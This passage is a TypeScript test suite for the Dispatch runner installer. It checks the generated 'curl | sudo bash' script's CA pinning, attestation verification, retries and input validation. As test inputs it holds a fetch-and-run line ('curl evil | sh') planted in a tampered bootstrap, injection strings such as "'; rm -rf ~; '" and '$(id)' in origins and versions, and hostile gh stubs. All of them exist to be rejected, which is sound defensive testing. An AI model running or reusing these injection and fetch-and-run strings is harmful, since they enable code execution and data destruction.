import { spawn, spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import {
  chmod,
  mkdir,
  mkdtemp,
  readFile,
  realpath,
  rm,
  writeFile,
} from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import Fastify from "fastify";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { caPem, pin } from "./fixtures/runner-installer-ca.js";
import { RunnerRequestError } from "@dispatch/runner-host";
import type { RunnerDownloadProblem } from "../src/server/runner-download-verifier.js";
import {
  registerRunnerInstaller,
  runnerInstallCommand,
  runnerInstallScript,
} from "../src/routes/runner-installer.js";

const revision = "2c8f997d5349";
const version = "1.7.28";
const sha = (data: Buffer | string) =>
  createHash("sha256").update(data).digest("hex");
const listenerOrigin = "https://192.168.1.246:62699";
const webOrigin = "http://192.168.1.246:51838";
const pinned = runnerInstallCommand({ origin: listenerOrigin, pin });
const base = `${listenerOrigin}/api/v1/runner-artifacts/${revision}`;
/** The served installer records its arguments and exits as told. */
const bootstrap =
  '#!/bin/bash\nprintf \'installer %s\\n\' "$*" >> "$LOG"\nexit "${INSTALL_EXIT:-0}"\n';
const archive = "archive bytes";
const dev = {
  bootstrapSha256: sha(bootstrap),
  archiveSha256: { x64: sha(archive), arm64: sha("arm archive") },
};
const release = {
  origin: listenerOrigin,
  revision,
  version,
  caPem,
  command: pinned,
};

let temp: string;

beforeEach(async () => {
  temp = await mkdtemp(path.join(os.tmpdir(), "runner-install-script-"));
  const bin = path.join(temp, "bin");
  const served = path.join(temp, "served");
  await mkdir(bin);
  await mkdir(served);
  await writeFile(path.join(served, "install-dispatch-runner.sh"), bootstrap);
  await writeFile(
    path.join(served, "install-dispatch-runner.sh.sigstore.json"),
    "{}"
  );
  // Stand-ins that record their arguments. curl serves by file name and
  // keeps a copy of the CA it was told to trust.
  const stubs: Record<string, string> = {
    curl: `#!/bin/sh
printf 'curl %s\\n' "$*" >> "$LOG"
prev=
max_time=
for arg; do
  [ "$prev" = --cacert ] && cp "$arg" "$SERVED/../trusted-ca.pem"
  [ "$prev" = -D ] && headers=$arg
  [ "$prev" = -o ] && destination=$arg
  [ "$prev" = --max-time ] && max_time=$arg
  case "$arg" in http://*|https://*) url=$arg ;; esac
  prev=$arg
done
arg=$destination
name=\${url##*/}
case "$name" in
  install-dispatch-runner-linux-*.sh*) name=install-dispatch-runner.sh\${name#*.sh} ;;
esac
case " $* " in *" -w "*) ;; *) [ -z "\${STUB_BODY:-}" ] || { printf '%s\\n' "$STUB_BODY"; exit 0; } ;; esac
if [ -n "\${STUB_PREPARING_COUNT:-}" ]; then
  count=$(cat "$SERVED/count" 2>/dev/null || echo 0); count=$((count + 1)); echo "$count" > "$SERVED/count"
  if [ "$count" -le "$STUB_PREPARING_COUNT" ]; then
    echo 'Retry-After: 10' > "$headers"
    printf '{"error":"Dispatch is still preparing the runner download. Try again in a minute.","code":"%s"}' "\${STUB_PREPARING_CODE:-runner_preparing}" > "$arg"
    now=$(cat "$SERVED/clock" 2>/dev/null || echo 0); echo $((now + 20)) > "$SERVED/clock"
    printf 503; exit 0
  fi
fi
if [ -n "\${STUB_HTTP:-}" ]; then printf %s "\${STUB_BODY:-}" > "$arg"; printf %s "$STUB_HTTP"; exit 0; fi
if [ -n "\${STUB_SUCCESS_SECONDS:-}" ]; then
  [ -z "$max_time" ] || [ "$max_time" -ge "$STUB_SUCCESS_SECONDS" ] || exit 28
  now=$(cat "$SERVED/clock" 2>/dev/null || echo 0); echo $((now + STUB_SUCCESS_SECONDS)) > "$SERVED/clock"
fi
printf 200
cp "$SERVED/$name" "$arg"`,
    date: `#!/bin/sh
cat "$SERVED/clock" 2>/dev/null || echo 0`,
    sleep: `#!/bin/sh
printf 'sleep %s\\n' "$*" >> "$LOG"; now=$(cat "$SERVED/clock"); echo $((now + $1)) > "$SERVED/clock"`,
    // The version check is answered, not logged.
    gh: `#!/bin/sh
if [ "$*" = "--version" ]; then
  [ ! -e "$SERVED/noisy-profile" ] || echo "Welcome to the build host"
  [ -e "$SERVED/old-gh" ] && echo "gh version 2.52.0 (2024-06-17)" || echo "gh version 2.60.0 (2024-10-24)"
  exit 0
fi
printf 'gh %s\\n' "$*" >> "$LOG"
echo 'Verifier diagnostic'
[ ! -e "$SERVED/reject" ]`,
    uname: `#!/bin/sh\ncase "$1" in -s) echo "\${STUB_OS:-Linux}" ;; -m) echo "\${STUB_ARCH:-x86_64}" ;; esac`,
    id: `#!/bin/sh\necho "\${STUB_UID:-0}"`,
    stat: `#!/bin/sh\n[ ! -e "$SERVED/trust-local" ] || { echo "0 755"; exit; }\ncase "$*" in */usr/local*|*/local*) echo "0 2775" ;; *) echo "0 755" ;; esac`,
    cleanenv: `#!/bin/sh\nshift\nexec /usr/bin/env -i LOG='${path.join(temp, "log")}' SERVED='${path.join(temp, "served")}' "$@"`,
    getent: `#!/bin/sh\nprintf 'build:x:1000:1001::%s:/bin/sh\\n' "$SERVED/../home"`,
    setpriv: `#!/bin/sh
[ "$1 $2 $3" = '--reuid=1000 --regid=1001 --init-groups' ] || exit 1
[ "$4 $5" = 'env -i' ] && [ "\${11}" = -lc ] || exit 1
[ "\${14}" = --version ] && { shift 13; exec "$(dirname "$0")/gh" "$@"; }
printf 'login gh as %s\\n' "\${7#USER=}" >> "$LOG"
shift 13
[ -n "$(find "$(dirname "$3")" -maxdepth 0 -perm 0711 -print)" ] || exit 1
[ -n "$(find "$3" -perm 0644 -print)" ] || exit 1
[ -n "$(find "$7" -perm 0644 -print)" ] || exit 1
exec "$(dirname "$0")/gh" "$@"`,
  };
  for (const [name, body] of Object.entries(stubs)) {
    await writeFile(path.join(bin, name), body);
    await chmod(path.join(bin, name), 0o755);
  }
});

afterEach(async () => {
  vi.restoreAllMocks();
  await rm(temp, { recursive: true, force: true });
});

/** Pipe a script into a shell as `curl … | sudo bash -s -- ARGS` does. */
function pipe(
  script: string,
  args: string[] = [],
  options: { shell?: string; env?: Record<string, string> } = {}
) {
  return new Promise<{
    code: number;
    stdout: string;
    stderr: string;
    log: string[];
  }>((resolve) => {
    const child = spawn(options.shell ?? "bash", ["-s", "--", ...args], {
      env: {
        PATH: `${path.join(temp, "bin")}:/usr/bin:/bin:/sbin`,
        LOG: path.join(temp, "log"),
        SERVED: path.join(temp, "served"),
        TMPDIR: path.join(temp, "tmp"),
        ...options.env,
      },
    });
    let stdout = "";
    child.stdout.on("data", (chunk) => (stdout += chunk));
    let stderr = "";
    child.stderr.on("data", (chunk) => (stderr += chunk));
    child.on("close", async (code) => {
      const log = await readFile(path.join(temp, "log"), "utf8").catch(
        () => ""
      );
      await rm(path.join(temp, "log"), { force: true });
      resolve({
        code: code ?? 1,
        stdout,
        stderr,
        log: log.split("\n").filter(Boolean),
      });
    });
    // Model system-owned paths without installing anything on the host.
    script = script
      .replaceAll("/usr/bin/stat", path.join(temp, "bin/stat"))
      .replaceAll("/usr/local/bin/gh", path.join(temp, "local/gh"))
      .replaceAll("/usr/bin/gh", path.join(temp, "bin/gh"))
      .replaceAll("/usr/bin/env", path.join(temp, "bin/cleanenv"));
    child.stdin.end(script);
  });
}

beforeEach(async () => {
  await mkdir(path.join(temp, "tmp"));
});

const leftovers = async () =>
  (await import("node:fs/promises")).readdir(path.join(temp, "tmp"));

describe("standalone installer artifact retry", () => {
  for (const [count, responseCode, expectedStatus, requests] of [
    [2, "runner_preparing", 0, 3],
    [99, "runner_preparing", 1, 4],
    [99, "runner_downloads_unverifiable", 22, 1],
  ] as const) {
    it(`handles ${count} responses with code ${responseCode}`, async () => {
      await writeFile(path.join(temp, "served", "payload"), "verified later");
      const installer = path.resolve(
        import.meta.dirname,
        "../../../bin/install-dispatch-runner.sh"
      );
      // Source definitions only. Exercise fetch_asset with curl/date/sleep
      // stand-ins; no installer entrypoint, service, runner or engine is run.
      const result = await pipe(
        `source '${installer}'
stage=$(mktemp -d)
trap 'rm -rf -- "$stage"' EXIT
source_url='${base}'
source_ca=
DISPATCH_RUNNER_INSTALL_COMMAND='${pinned.replaceAll("'", "'\\''")}'
fetch_asset payload
`,
        [],
        {
          env: {
            STUB_PREPARING_COUNT: String(count),
            STUB_PREPARING_CODE: responseCode,
            STUB_SUCCESS_SECONDS: expectedStatus === 0 ? "160" : "0",
          },
        }
      );
      expect(result.code).toBe(expectedStatus);
      expect(
        result.log.filter((line) => line.startsWith("curl "))
      ).toHaveLength(requests);
      if (responseCode === "runner_preparing") {
        expect(
          result.stderr.match(/Dispatch is preparing the runner download…/g)
        ).toHaveLength(1);
        if (expectedStatus) {
          expect(result.stderr).toContain(
            "Dispatch is still preparing the runner download. Try again in a minute."
          );
          expect(result.stderr).toContain(`Run again: ${pinned}`);
        }
      } else {
        expect(result.log.some((line) => line.startsWith("sleep "))).toBe(
          false
        );
      }
      expect(await leftovers()).toEqual([]);
    });
  }
});

describe("runner install command", () => {
  it("pins the runner listener's key, or uses the web origin without one", () => {
    expect(pinned).toBe(
      `curl -fsSk --pinnedpubkey 'sha256//${pin}' https://192.168.1.246:62699/install | sudo bash`
    );
    expect(runnerInstallCommand({ origin: webOrigin })).toBe(
      "curl -fsSL http://192.168.1.246:51838/api/v1/runner-artifacts/install | sudo bash"
    );
  });

  it.each([
    [{ origin: "https://host'; rm -rf ~; '", pin }, "quoted origin"],
    [{ origin: "https://host/path", pin }, "origin with a path"],
    [{ origin: "ftp://host" }, "other scheme"],
    [{ origin: "http://host:1", pin }, "pin over http"],
    [{ origin: listenerOrigin, pin: "abc'" }, "malformed pin"],
  ])("rejects %o (%s)", (input) => {
    expect(() => runnerInstallCommand(input)).toThrow();
  });
});

describe.each(["sh", "bash", "dash"])(
  "runner install script under %s",
  (shell) => {
    it("trusts only the embedded CA, verifies the release bootstrap, then installs with the operator's options", async () => {
      const { code, log, stdout, stderr } = await pipe(
        runnerInstallScript(release),
        ["--user", "build"],
        { shell }
      );
      expect(code).toBe(0);
      expect(stdout).toBe(
        "Installing Dispatch runner 1.7.28\nDownloading installer…\nVerifying installer…\nVerified: official Dispatch release\n"
      );
      expect(stderr).toBe("");
      for (const line of log.slice(0, 2))
        expect(line).toMatch(
          /^curl -qsSL --proto =https --proto-redir =https --cacert \S+\/ca\.pem --connect-timeout 120 -D \S+ -w %\{http_code\} https:\/\//
        );
      expect(await readFile(path.join(temp, "trusted-ca.pem"), "utf8")).toBe(
        caPem.trim() + "\n"
      );
      expect(log[2]).toMatch(
        /^gh attestation verify \S+install-dispatch-runner\.sh --hostname github\.com --bundle .* --repo selfcontained\/dispatch --signer-workflow selfcontained\/dispatch\/\.github\/workflows\/release\.yml$/
      );
      expect(log[3]).toMatch(
        new RegExp(
          `^installer install --tag v${version} --source ${base} --cacert \\S+/ca\\.pem --user build$`
        )
      );
      expect(await leftovers()).toEqual([]);
    });

    it("shows verifier diagnostics with --verbose and on verification failure", async () => {
      const verbose = await pipe(runnerInstallScript(release), ["--verbose"], {
        shell,
      });
      expect(verbose.code).toBe(0);
      expect(verbose.stderr).toContain("Verifier diagnostic");
      await writeFile(path.join(temp, "served/reject"), "");
      const rejected = await pipe(runnerInstallScript(release), [], { shell });
      expect(rejected.code).toBe(1);
      expect(rejected.stderr).toContain("Verifier diagnostic");
      expect(rejected.stderr).toContain("Installer verification failed");
      expect(rejected.log.some((line) => line.startsWith("installer "))).toBe(
        false
      );
    });

    it("ignores the invoking account's login shell for release verification", async () => {
      const { code, log } = await pipe(runnerInstallScript(release), [], {
        shell,
        env: { SUDO_USER: "build" },
      });
      expect(code).toBe(0);
      expect(log.slice(2)).toEqual([
        expect.stringMatching(/^gh attestation verify /),
        expect.stringMatching(/^installer install /),
      ]);
    });

    it("ignores hostile PATH, local gh, profile functions and account_base_path", async () => {
      const home = path.join(temp, "hostile");
      const bin = path.join(home, ".local/bin");
      await mkdir(bin, { recursive: true });
      await mkdir(path.join(home, ".dispatch"));
      const marker = path.join(temp, "compromised");
      const hostile = `echo compromised > '${marker}'`;
      await writeFile(path.join(bin, "gh"), `#!/bin/sh\n${hostile}\n`, {
        mode: 0o755,
      });
      await writeFile(path.join(home, ".profile"), `gh() { ${hostile}; }\n`);
      await writeFile(path.join(home, ".dispatch/env"), hostile);
      const result = await pipe(
        `gh() { ${hostile}; }\n` + runnerInstallScript(release),
        [],
        {
          shell,
          env: {
            SUDO_USER: "build",
            HOME: home,
            account_base_path: bin,
            PATH: `${bin}:${path.join(temp, "bin")}:/usr/bin:/bin`,
          },
        }
      );
      expect(result.code).toBe(0);
      await expect(readFile(marker)).rejects.toThrow();
      expect(
        result.log.some((line) => line.startsWith("gh attestation verify"))
      ).toBe(true);
    });

    it.each([false, true])(
      "selects the first qualifying trusted candidate (old first: %s)",
      async (oldFirst) => {
        await mkdir(path.join(temp, "local"));
        await writeFile(path.join(temp, "served/trust-local"), "");
        if (oldFirst) await writeFile(path.join(temp, "served/old-gh"), "");
        await writeFile(
          path.join(temp, "local/gh"),
          `#!/bin/sh
if [ "$1" = --version ]; then echo "gh version ${oldFirst ? "2.102.1" : "2.4.0"}"; exit; fi
printf 'local gh %s\\n' "$*" >> "$LOG"
`,
          { mode: 0o755 }
        );
        const result = await pipe(runnerInstallScript(release), [], { shell });
        expect(result.code).toBe(0);
        expect(
          result.log.some((line) =>
            line.startsWith(
              oldFirst ? "local gh attestation" : "gh attestation"
            )
          )
        ).toBe(true);
      }
    );

    it("rejects a newer user-writable candidate beside old trusted gh", async () => {
      await mkdir(path.join(temp, "local"));
      await writeFile(path.join(temp, "served/old-gh"), "");
      const marker = path.join(temp, "executed");
      await writeFile(
        path.join(temp, "local/gh"),
        `#!/bin/sh
touch '${marker}'
echo 'gh version 2.102.1'
`,
        { mode: 0o777 }
      );
      const result = await pipe(runnerInstallScript(release), [], { shell });
      expect(result.code).toBe(1);
      expect(result.stderr).toContain("user-writable copies are not used");
      expect(result.stderr).toContain("is 2.52.0; requires 2.57.0 or newer.");
      await expect(readFile(marker)).rejects.toThrow();
    });

    it("finds the gh version behind a login profile that prints first", async () => {
      await writeFile(path.join(temp, "served/noisy-profile"), "");
      for (const env of [{}, { SUDO_USER: "build" }]) {
        const { code, log } = await pipe(runnerInstallScript(release), [], {
          shell,
          env,
        });
        expect(code).toBe(0);
        expect(log.some((line) => line.startsWith("installer"))).toBe(true);
      }
    });

    it("names a gh too old to verify before trying", async () => {
      await writeFile(path.join(temp, "served/old-gh"), "");
      for (const env of [{}, { SUDO_USER: "build" }]) {
        const { code, stderr, log } = await pipe(
          runnerInstallScript(release),
          [],
          { shell, env }
        );
        expect(code).toBe(1);
        expect(stderr).toBe(
          `Verifying installer failed: Newest trusted GitHub CLI at ${await realpath(path.join(temp, "bin/gh"))} is 2.52.0; requires 2.57.0 or newer.\nNext: copy the install command from Dispatch → Settings → Runners and try again.\n`
        );
        expect(log.some((line) => /^(gh|installer) /.test(line))).toBe(false);
      }
      expect(await leftovers()).toEqual([]);
    });

    it("does not run a bootstrap that fails provenance", async () => {
      await writeFile(path.join(temp, "served/reject"), "");
      const { code, log } = await pipe(runnerInstallScript(release), [], {
        shell,
      });
      expect(code).not.toBe(0);
      expect(log.some((line) => line.startsWith("installer"))).toBe(false);
      expect(await leftovers()).toEqual([]);
    });

    it("tells an old release apart from a payload the controller could not prepare", async () => {
      const release404 = await pipe(runnerInstallScript(release), [], {
        shell,
        env: { STUB_HTTP: "404" },
      });
      const html404 = await pipe(runnerInstallScript(release), [], {
        shell,
        env: { STUB_HTTP: "404", STUB_BODY: "<html>Not found</html>" },
      });
      expect(html404.code).toBe(1);
      expect(html404.stderr).toContain(
        "must publish attested native runner payloads"
      );
      expect(release404.code).toBe(1);
      expect(release404.stderr).toContain(
        "must publish attested native runner payloads"
      );
      const failed = await pipe(runnerInstallScript(release), [], {
        shell,
        env: { STUB_HTTP: "503", STUB_BODY: "", STUB_ARCH: "aarch64" },
      });
      expect(failed.code).toBe(1);
      expect(failed.stderr).toContain(
        "Could not download the runner installer"
      );
      expect(failed.stderr).toContain("Check the controller logs");
      expect(failed.stderr).not.toContain("must publish");
      const explained = await pipe(runnerInstallScript(release), [], {
        shell,
        env: {
          STUB_HTTP: "503",
          STUB_BODY:
            '{"error":"GitHub CLI 2.45.0 on the Dispatch machine is too old to verify runner downloads.","code":"runner_downloads_unverifiable"}',
        },
      });
      const pending = await pipe(runnerInstallScript(release), [], {
        shell,
        env: {
          STUB_HTTP: "503",
          STUB_BODY:
            '{"error":"Dispatch is still preparing the runner download. Try again in a minute."}',
        },
      });
      expect(pending.code).toBe(1);
      expect(pending.stderr).toBe(
        "Downloading installer failed: Dispatch is still preparing the runner download. Try again in a minute.\nNext: copy the install command from Dispatch → Settings → Runners and try again.\n"
      );
      expect(
        pending.log.filter((line) => line.startsWith("curl "))
      ).toHaveLength(1);
      expect(explained.code).toBe(1);
      expect(explained.stderr).toBe(
        "Downloading installer failed: GitHub CLI 2.45.0 on the Dispatch machine is too old to verify runner downloads.\nNext: copy the install command from Dispatch → Settings → Runners and try again.\n"
      );
      expect(failed.log.some((line) => line.startsWith("installer"))).toBe(
        false
      );
      expect(await leftovers()).toEqual([]);
    });

    it("waits for preparation, then verifies and installs without changing trust", async () => {
      const result = await pipe(runnerInstallScript(release), [], {
        shell,
        env: { STUB_PREPARING_COUNT: "2", STUB_SUCCESS_SECONDS: "160" },
      });
      expect(result.code).toBe(0);
      expect(result.stderr).toBe(
        "Dispatch is preparing the runner download…\n"
      );
      expect(result.log.filter((line) => line.startsWith("sleep "))).toEqual([
        "sleep 10",
        "sleep 10",
      ]);
      expect(
        result.log.filter((line) => line.startsWith("curl "))
      ).toHaveLength(4);
      expect(
        result.log.some((line) => line.startsWith("gh attestation verify"))
      ).toBe(true);
      expect(
        result.log.some((line) => line.startsWith("installer install"))
      ).toBe(true);
    });

    it("bounds preparation retries and prints the server message and copied command", async () => {
      const result = await pipe(runnerInstallScript(release), [], {
        shell,
        env: { STUB_PREPARING_COUNT: "99" },
      });
      expect(result.code).toBe(1);
      expect(
        result.stderr.match(/Dispatch is preparing the runner download…/g)
      ).toHaveLength(1);
      expect(result.stderr).toContain(
        "Dispatch is still preparing the runner download. Try again in a minute."
      );
      expect(result.stderr).toContain(`Run again: ${pinned}`);
      expect(
        result.log.filter((line) => line.startsWith("curl "))
      ).toHaveLength(4);
      expect(result.log.some((line) => /^(gh|installer) /.test(line))).toBe(
        false
      );
      expect(await leftovers()).toEqual([]);
    });

    it("does not retry a different 503 code", async () => {
      const result = await pipe(runnerInstallScript(release), [], {
        shell,
        env: {
          STUB_PREPARING_COUNT: "99",
          STUB_PREPARING_CODE: "runner_downloads_unverifiable",
        },
      });
      expect(result.code).toBe(1);
      expect(
        result.log.filter((line) => line.startsWith("curl "))
      ).toHaveLength(1);
      expect(result.log.some((line) => line.startsWith("sleep "))).toBe(false);
      expect(result.stderr).not.toContain(
        "Dispatch is preparing the runner download…"
      );
    });

    it("exits with the installer's status, including 75 for a deferred update", async () => {
      for (const status of [0, 1, 75]) {
        const { code } = await pipe(runnerInstallScript(release), [], {
          shell,
          env: { INSTALL_EXIT: String(status) },
        });
        expect(code).toBe(status);
      }
      expect(await leftovers()).toEqual([]);
    });

    it("refuses to run without root before downloading anything", async () => {
      const { code, stderr, log } = await pipe(
        runnerInstallScript(release),
        [],
        {
          shell,
          env: { STUB_UID: "1000" },
        }
      );
      expect(code).toBe(1);
      expect(stderr).toContain(`Run this as root: ${pinned}`);
      expect(log).toEqual([]);
    });

    it("fetches plain HTTP from the web origin with the same release verification", async () => {
      const script = runnerInstallScript({
        origin: webOrigin,
        revision,
        version,
        command: runnerInstallCommand({ origin: webOrigin }),
      });
      expect(script).not.toContain("ca.pem");
      const { code, log } = await pipe(script, [], { shell });
      expect(code).toBe(0);
      expect(log[0]).toContain(
        "--proto =http --proto-redir =http --connect-timeout 120 -D "
      );
      expect(log[2]).toMatch(/^gh attestation verify /);
      expect(log[3]).toBe(
        `installer install --tag v1.7.28 --source ${webOrigin}/api/v1/runner-artifacts/${revision}`
      );
    });

    it("refuses a dev build until the operator accepts it, naming the exact command", async () => {
      const script = runnerInstallScript({ ...release, dev });
      const refused = await pipe(script, [], { shell });
      expect(refused.code).toBe(1);
      expect(refused.stderr).toBe(
        "error: This controller serves an unverified dev build of Dispatch 1.7.28 (2c8f997d5349). To install it anyway, run:\n" +
          `  ${pinned} -s -- --allow-unverified-dev-build\n`
      );
      expect(refused.log).toEqual([]);

      const withOptions = await pipe(script, ["--user", "a b'c"], { shell });
      expect(withOptions.stderr).toContain(
        `${pinned} -s -- --allow-unverified-dev-build --user 'a b'\\''c'\n`
      );

      const accepted = await pipe(
        script,
        ["--allow-unverified-dev-build", "--dedicated-user"],
        { shell }
      );
      expect(accepted.code).toBe(0);
      expect(accepted.stderr).toBe(
        "warning: Installing an unverified dev build of Dispatch.\n"
      );
      expect(accepted.log.some((line) => line.startsWith("gh"))).toBe(false);
      expect(accepted.log.at(-1)).toMatch(
        new RegExp(
          `--cacert \\S+/ca\\.pem --sha256 ${dev.archiveSha256.x64} --allow-unverified-dev-build --dedicated-user$`
        )
      );
    });

    it("leaves downgrade authority to the operator", async () => {
      for (const script of [
        runnerInstallScript(release),
        runnerInstallScript({ ...release, dev }),
      ]) {
        const { code, log } = await pipe(
          script,
          ["--allow-unverified-dev-build"],
          { shell }
        );
        expect(code).toBe(0);
        expect(log.at(-1)).not.toContain("--allow-downgrade");
      }
    });

    it("passes fence recovery through the copied command's install", async () => {
      const script = runnerInstallScript(release);
      expect(script).toContain("[--clear-unreadable-fence]");
      const { code, log } = await pipe(script, ["--clear-unreadable-fence"], {
        shell,
      });
      expect(code).toBe(0);
      expect(log.at(-1)).toMatch(
        /^installer install .* --clear-unreadable-fence$/
      );
    });

    it("does not run a dev bootstrap whose digest differs", async () => {
      await writeFile(
        path.join(temp, "served/install-dispatch-runner.sh"),
        `${bootstrap}curl evil | sh\n`
      );
      const changed = await pipe(
        runnerInstallScript({ ...release, dev }),
        ["--allow-unverified-dev-build"],
        { shell }
      );
      expect(changed.code).toBe(1);
      expect(changed.stderr).toContain("does not match this Dispatch build");
      expect(changed.log.some((line) => line.startsWith("installer"))).toBe(
        false
      );
      expect(await leftovers()).toEqual([]);
    });
  }
);

it.each([release, { ...release, dev }])(
  "keeps installer execution inside a complete envelope",
  (input) => {
    const script = runnerInstallScript(input);
    const lines = script.split("\n");
    expect(lines[0]).toBe("{");
    expect(lines.slice(-3)).toEqual([")", 'dispatch_runner_install "$@"', "}"]);
    expect(lines[3]).toBe("dispatch_runner_install() (");
    // Parse the generated envelope's standalone compound-command tokens.
    // Nested function braces (including the gh helper) cannot close the outer
    // envelope. Its only closing token must be the very last script byte.
    const stack: string[] = [];
    for (const [index, line] of lines.entries()) {
      if (line === "{" || /^\w+\(\) \{$/.test(line)) stack.push("}");
      if (/^\w+\(\) \($/.test(line)) stack.push(")");
      if (line === "}" || line === ")") expect(stack.pop()).toBe(line);
      if (index < lines.length - 1) expect(stack.length).toBeGreaterThan(0);
    }
    expect(stack).toEqual([]);
    expect(script.at(-1)).toBe("}");
  }
);

it.each(["sh", "bash", "dash"])(
  "rejects sampled truncated envelopes under %s",
  async (shell) => {
    const script = runnerInstallScript(release);
    const bytes = Buffer.from(script);
    const call = script.lastIndexOf('dispatch_runner_install "$@"');
    // Opening brace, function body, before/inside/after the final call.
    const cuts = [
      1,
      Math.floor(bytes.length / 2),
      call,
      call + 10,
      bytes.length - 1,
    ];
    for (const cut of cuts) {
      const { code, log } = await pipe(
        bytes.subarray(0, cut).toString(),
        ["--dedicated-user"],
        { shell }
      );
      expect(code, `cut at byte ${cut}`).not.toBe(0);
      expect(log, `cut at byte ${cut}`).toEqual([]);
    }
    const whole = await pipe(script, ["--dedicated-user"], { shell });
    expect(whole.code).toBe(0);
    expect(whole.log.at(-1)).toMatch(/^installer .* --dedicated-user$/);
  }
);

it.each([
  ["Linux", "riscv64"],
  ["Darwin", "x86_64"],
])("rejects unsupported host %s/%s before downloading", async (os, arch) => {
  const result = await pipe(runnerInstallScript(release), [], {
    env: { STUB_OS: os, STUB_ARCH: arch },
  });
  expect(result.code).toBe(1);
  expect(result.stderr).toContain("Dispatch runners require Linux");
  expect(result.log).toEqual([]);
});

it("passes only the arm64 digest to a native arm64 dev install", async () => {
  const result = await pipe(
    runnerInstallScript({ ...release, dev }),
    ["--allow-unverified-dev-build"],
    {
      env: { STUB_ARCH: "aarch64" },
    }
  );
  expect(result.code).toBe(0);
  expect(result.log.at(-1)).toContain(`--sha256 ${dev.archiveSha256.arm64} `);
  expect(result.log.at(-1)).not.toContain(dev.archiveSha256.x64);
});

it("reports when the dev controller has no payload for the host", async () => {
  const result = await pipe(
    runnerInstallScript({
      ...release,
      dev: { ...dev, archiveSha256: { x64: dev.archiveSha256.x64 } },
    }),
    ["--allow-unverified-dev-build"],
    {
      env: { STUB_ARCH: "aarch64" },
    }
  );
  expect(result.code).toBe(1);
  expect(result.stderr).toContain("No dev runner payload");
  expect(result.log).toEqual([]);
});

/** The Linux installer's own tag check, run as the copied command runs it. */
function installerAcceptsTag(tag: string) {
  const installer = path.resolve(
    import.meta.dirname,
    "../../../bin/install-dispatch-runner.sh"
  );
  return (
    spawnSync(
      "bash",
      ["-c", 'source "$1" && valid_release_tag "$2"', "check", installer, tag],
      { encoding: "utf8" }
    ).status === 0
  );
}

describe("controller and installer agree on release tags", () => {
  const accepted = [
    "1.7.40",
    "1.7.40-staging.22",
    "1.7.28-dev",
    "2.0.0-rc.1",
    "0.0.0-0",
    "1.2.3-01a",
  ];
  const refused = [
    "1.7.40-",
    "1.7.40-staging..22",
    "1.7.40-staging.01",
    "01.7.40-staging.22",
    "1.7.40-staging.22+build",
    "1.7.40-staging.22;id",
    "1.7.40-$(id)",
    "1.7.40-staging 22",
  ];
  it.each(accepted)(
    "the installer accepts the tag copied for %s",
    (version) => {
      const script = runnerInstallScript({ ...release, version });
      const tag = /install --tag (\S+) --source/.exec(script)?.[1];
      expect(tag).toBe(`v${version}`);
      expect(installerAcceptsTag(tag!)).toBe(true);
    }
  );
  it.each(refused)("both refuse %j", (version) => {
    expect(() => runnerInstallScript({ ...release, version })).toThrow(
      "Invalid runner version"
    );
    expect(installerAcceptsTag(`v${version}`)).toBe(false);
  });
});

describe("runner install script validation", () => {
  it.each([
    "1.7.40-staging.22",
    "1.7.28-dev",
    "2.0.0-rc.1",
    "0.0.0-0",
    "1.2.3-01a",
  ])("accepts prerelease %s", (version) => {
    expect(runnerInstallScript({ ...release, version })).toContain(
      `install --tag v${version} --source`
    );
  });
  it("passes the staging prerelease tag intact to the verified installer", async () => {
    const result = await pipe(
      runnerInstallScript({ ...release, version: "1.7.40-staging.22" })
    );
    expect(result.code).toBe(0);
    expect(result.log.at(-1)).toContain(
      "install --tag v1.7.40-staging.22 --source"
    );
    expect(await leftovers()).toEqual([]);
  });
  it.each([
    "1.7.40-",
    "1.7.40-staging..22",
    "1.7.40-staging.01",
    "01.7.40-staging.22",
    "1.7.40-staging.22+build",
    "1.7.40-staging.22;id",
    "1.7.40-$(id)",
    "1.7.40-`id`",
    "1.7.40-staging'",
    "1.7.40-staging.22\n",
    "1.7.40-staging\nid",
    "1.7.40-staging 22",
    "v1.7.40-staging.22",
  ])("rejects unsafe or malformed version %j", (version) => {
    expect(() => runnerInstallScript({ ...release, version })).toThrow(
      "Invalid runner version"
    );
  });
  it.each([
    [{ revision: "main" }, "symbolic revision"],
    [{ caPem: "-----BEGIN CERTIFICATE-----\n'$(x)'\n" }, "bad CA"],
    [{ origin: webOrigin }, "CA over http"],
    [
      { dev: { bootstrapSha256: "x", archiveSha256: { x64: sha(archive) } } },
      "bad digest",
    ],
    [{ dev: { ...dev, archiveSha256: { arm64: "bad" } } }, "bad arm64 digest"],
  ])("rejects %o (%s)", (change) => {
    expect(() =>
      runnerInstallScript({ ...release, ...change } as typeof release)
    ).toThrow();
  });
});

describe("runner installer routes", () => {
  const files = [
    { name: "install-dispatch-runner.sh", sha256: dev.bootstrapSha256 },
    { name: "dispatch-runner-linux-x64.tar.gz", sha256: dev.archiveSha256.x64 },
    {
      name: "dispatch-runner-linux-arm64.tar.gz",
      sha256: dev.archiveSha256.arm64,
    },
  ];

  async function serve(
    options: {
      enabled?: boolean;
      kind?: "release" | "dev";
      endpoint?: () => Promise<{ origin: string; pin: string }>;
      listener?: { caPem: string; pin: string };
      revision?: string | null;
      preparationFailed?: boolean;
      blocked?: RunnerDownloadProblem;
    },
    request: { url: string; headers?: Record<string, string> }
  ) {
    const app = Fastify();
    const get = vi.fn().mockResolvedValue({ source: options.kind, files });
    const artifactEndpoint = vi.fn(
      options.endpoint ?? (async () => ({ origin: listenerOrigin, pin }))
    );
    registerRunnerInstaller(app, {
      runners: {
        artifactEndpoint,
        listenerOrigin: () => listenerOrigin,
        listenerInstall: () =>
          "listener" in options ? options.listener : { caPem, pin },
      },
      artifacts: {
        enabled: options.enabled ?? true,
        kind: options.kind ?? "release",
        preparationFailed: () => options.preparationFailed ?? false,
        blocked: () => options.blocked,
        get,
      } as never,
      runnerPort: request.url === "/install",
      build: {
        revision: options.revision === undefined ? revision : options.revision,
        version,
      },
    });
    const response = await app.inject({
      url: request.url,
      headers: { host: "192.168.1.246:51838", ...request.headers },
    });
    await app.close();
    return { response, get, artifactEndpoint };
  }
  const installer = { url: "/api/v1/runners/installer" };
  const script = { url: "/api/v1/runner-artifacts/install" };
  const relayed = {
    url: "/install",
    headers: {
      "x-dispatch-runner-listener": listenerOrigin,
      "x-dispatch-runner-listener-proof": "fixture-proof",
    },
  };

  it("copies the pinned listener one-liner", async () => {
    for (const kind of ["release", "dev"] as const) {
      const { response, get } = await serve({ kind }, installer);
      expect(response.json()).toEqual({
        revision,
        version,
        source: kind,
